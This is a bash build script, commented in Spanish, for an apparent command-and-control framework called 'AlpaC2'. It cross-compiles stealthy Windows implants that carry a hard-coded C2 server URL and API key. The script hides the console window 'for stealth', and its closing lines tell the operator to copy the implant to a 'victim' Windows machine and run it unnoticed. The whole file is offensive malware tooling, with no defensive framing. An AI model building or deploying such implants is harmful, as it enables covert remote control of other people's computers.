#!/usr/bin/env bash
# AlpaC2 — Windows implant build script (cross-compile desde Linux/Ubuntu)
# No requiere Windows, no requiere mingw — CGO_ENABLED=0 es suficiente.
#
# USO:
#   C2_URL=http://<TU_IP_PUBLICA>:8080 C2_KEY="$C2_KEY" bash build.sh
#   C2_URL=http://<TU_IP_PUBLICA>:8080 C2_KEY=mi_clave bash build.sh

set -e
cd "$(dirname "$0")"

URL="${C2_URL:-http://127.0.0.1:8080}"
: "${C2_KEY:?Set C2_KEY to your private API key before building}"
KEY="$C2_KEY"
DIST="../../dist"

# -H windowsgui → sin ventana de consola en Windows (stealth)
LDFLAGS="-s -w -H windowsgui -X main.C2URL=${URL} -X main.APIKey=${KEY}"

mkdir -p "$DIST"

echo "[*] Building Windows amd64..."
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 \
  go build -ldflags="$LDFLAGS" -trimpath -o "${DIST}/implant_windows_amd64.exe" .

echo "[*] Building Windows 386 (32-bit)..."
CGO_ENABLED=0 GOOS=windows GOARCH=386 \
  go build -ldflags="$LDFLAGS" -trimpath -o "${DIST}/implant_windows_386.exe" .

echo ""
echo "[+] AlpaC2 Windows implants en ${DIST}/"
ls -lh "${DIST}"/implant_windows_*
echo ""
echo "    IP del C2 bakeada: ${URL}"
echo ""
echo "    Despliegue en víctima Windows:"
echo "      Copia implant_windows_amd64.exe al target y ejecútalo"
echo "      No requiere instalaciones. No aparece ventana de consola."
